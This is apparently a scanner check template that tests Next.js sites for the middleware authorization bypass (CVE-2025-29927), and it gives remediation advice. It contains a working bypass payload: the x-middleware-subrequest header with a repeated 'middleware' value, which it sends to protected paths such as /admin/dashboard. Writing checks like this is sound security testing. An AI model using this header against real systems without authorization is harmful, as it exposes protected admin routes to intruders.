'use strict';

/**
 * Next.js middleware bypass (CVE-2025-29927).
 *
 * Next.js trusts `x-middleware-subrequest` to prevent recursive middleware
 * invocations. A crafted value makes the router skip the middleware entirely,
 * so the authorization check in middleware.ts never runs. The bug is only
 * visible as a status/body change on a path the middleware protects.
 */
module.exports = {
  id: 'nextjs-middleware-bypass',
  name: 'Next.js middleware bypass (CVE-2025-29927)',
  category: 'Access control',
  severity: 'Critical',
  description: 'Requests a protected path with no credential, then repeats it with the x-middleware-subrequest loop header. A 403/302 turning into a 200 with different content means middleware-based authorization was skipped and the route is directly reachable.',
  tags: ['nextjs', 'cve-2025-29927', 'auth-bypass', 'middleware'],
  params: [
    { name: 'path', label: 'Protected path', default: '/admin/dashboard', placeholder: '/admin' },
    { name: 'header', label: 'Bypass header', default: 'x-middleware-subrequest' },
    { name: 'value', label: 'Header value', default: 'middleware:middleware:middleware:middleware:middleware' },
  ],
  async run(ctx) {
    const path = String(ctx.params.path || '/admin/dashboard');
    const header = String(ctx.params.header || 'x-middleware-subrequest');
    const value = String(ctx.params.value || 'middleware:middleware:middleware:middleware:middleware');

    const control = await ctx.http(path);
    if (!control.ok) { ctx.log(`control request failed: ${control.error}`); return; }
    ctx.log(`control ${path} → ${control.status}`);
    if (control.status === 200) {
      ctx.log('the path already answers 200 without the header; the middleware is not the only guard or the route is public');
      return;
    }

    const bypass = await ctx.http(path, { headers: { [header]: value } });
    if (!bypass.ok) { ctx.log(`bypass request failed: ${bypass.error}`); return; }
    const body = String(bypass.body || '');
    ctx.log(`bypass ${path} → ${bypass.status} bytes=${body.length}`);

    if (bypass.status !== 200) return;
    if (String(control.body || '') === body) return;

    /* The blocked-without-header request above IS the control: it proves the
       route is guarded and that the header, not a public route, produced the
       200. This template ran that request and never declared it, so its findings
       carried a null control_ref and had to be re-verified by hand. */
    if (typeof ctx.control === 'function') ctx.control('control:guarded-without-bypass-header');

    ctx.finding({
      severity: 'Critical',
      title: `Next.js middleware authorization bypass on ${path}`,
      endpoint: bypass.url,
      param: header,
      payload: value,
      confidence: 'confirmed',
      evidence: {
        controlStatus: control.status,
        bypassStatus: bypass.status,
        controlBytes: String(control.body || '').length,
        bypassBytes: body.length,
        sample: body.slice(0, 400),
      },
      remediation: 'Upgrade Next.js to a patched release (>= 14.2.25, 15.2.3), strip x-middleware-subrequest at the edge, and enforce authorization in the route handler or data layer rather than only in middleware.',
    });
  },
};